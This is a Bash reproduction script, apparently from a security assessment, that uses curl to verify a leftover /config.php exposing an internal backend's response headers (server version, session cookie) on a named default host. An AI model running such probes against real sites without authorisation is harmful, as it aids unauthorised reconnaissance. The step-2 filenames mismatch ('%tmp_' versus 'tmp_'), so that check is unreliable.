#!/usr/bin/env bash
# 遗留调试文件 /config.php 未授权回显内网后端原始响应头
#   —— 一次拿 openresty 精确版本 + 内网 PHPSESSID，并判定是"静态快照"还是"实时代理"
#
# 用法: T=https://<TARGET_HOST> bash repro.sh
# 注意: 本机挂代理时务必 --noproxy '*'，否则代理页会造出假 200 和"每次都不一样"的假 SSRF

set -u
T="${T:-https://www.pc8833.com}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36}"
OUT=./config_php_dump.txt

echo "=== [1] 基线：一发定性 ==="
curl -sk --noproxy '*' -A "$UA" -H 'Accept: */*' \
     -D ./config_php_hdr.txt -o "$OUT" \
     -w 'code=%{http_code} size=%{size_download} ct=%{content_type}\n' \
     "$T/config.php"

echo "--- 正文前 400 字节（应含 HTTP/1.1 200 OK / Server / Set-Cookie 等头行）---"
head -c 400 "$OUT"; echo

echo
echo "=== [2] 稳定性：5 次采样 md5 + 内嵌 Date/PHPSESSID 是否变化 ==="
# md5 恒定 且 Date/PHPSESSID 不变 => 遗留静态快照（不是 SSRF 实时抓取）
for i in 1 2 3 4 5; do
  curl -sk --noproxy '*' -A "$UA" "$T/config.php" | tee "%tmp_$i.txt" | md5sum
done
grep -h -a -E '^(Date|Set-Cookie):' tmp_*.txt 2>/dev/null
rm -f tmp_*.txt

echo
echo "=== [3] 对照：参数/方法/同目录 PHP ==="
# 带 query 触发应用层 302 -> 说明 200/423B 走的是应用正常输出路径，参数不可控
curl -sk --noproxy '*' -o /dev/null -w 'GET ?x=1      -> %{http_code} %{redirect_url}\n' "$T/config.php?x=1"
# POST 被忽略：仍 200/423
curl -sk --noproxy '*' -X POST -d 'a=1' -o /dev/null -w 'POST body     -> %{http_code} %{size_download}\n' "$T/config.php"
# HEAD 正常
curl -sk --noproxy '*' -I -o /dev/null -w 'HEAD          -> %{http_code}\n' "$T/config.php"
# 同目录确知会被 PHP 执行的路径：200/0B 表示 nginx php location 是 \.php$ 精确匹配，
# 从而排除"nginx 把 config.php 当静态文件直出"这一解释
curl -sk --noproxy '*' -o /dev/null -w 'GET /data/config.php -> %{http_code} %{size_download}\n' "$T/data/config.php"
curl -sk --noproxy '*' -o /dev/null -w 'GET /data/config.php/ -> %{http_code} %{redirect_url}\n' "$T/data/config.php/"

echo
echo "=== [4] 判据 ==="
cat <<'EOF'
三条同时成立才判为"遗留调试文件泄露内网后端响应头":
  a) 200 且正文是 HTTP 响应头格式（Server/Date/Set-Cookie 等）；
  b) 多次采样 md5 恒定 + 内嵌 Date 与 PHPSESSID 不变  => 静态快照（因此不构成 SSRF）；
  c) 带 query 触发 302/被应用接管                  => 文件经应用链路输出，非 nginx 静态直出。
参考样本（2026-11 实测）：
  HTTP/2 200, content-length: 423, content-type: text/html; charset=gbk
  正文: HTTP/1.1 200 OK
        Server: openresty/1.27.1.1
        Date: <后端生成时间，固定不变>
        Content-Type: text
        Transfer-Encoding: chunked
        Connection: keep-alive
        Vary: Accept-Encoding
        Set-Cookie: PHPSESSID=<REDACTED>; expires=<固定>; path=/; HttpOnly
        Expires: Thu, 19 Nov 1981 08:52:00 GMT
        Cache-Control: no-store, no-cache, must-revalidate, post-check=0, pre-check=0
        Pragma: no-cache
  md5 恒定样本: 6f2b22328323f236c9a4cd0a03ce05ce（5/5 次一致）
EOF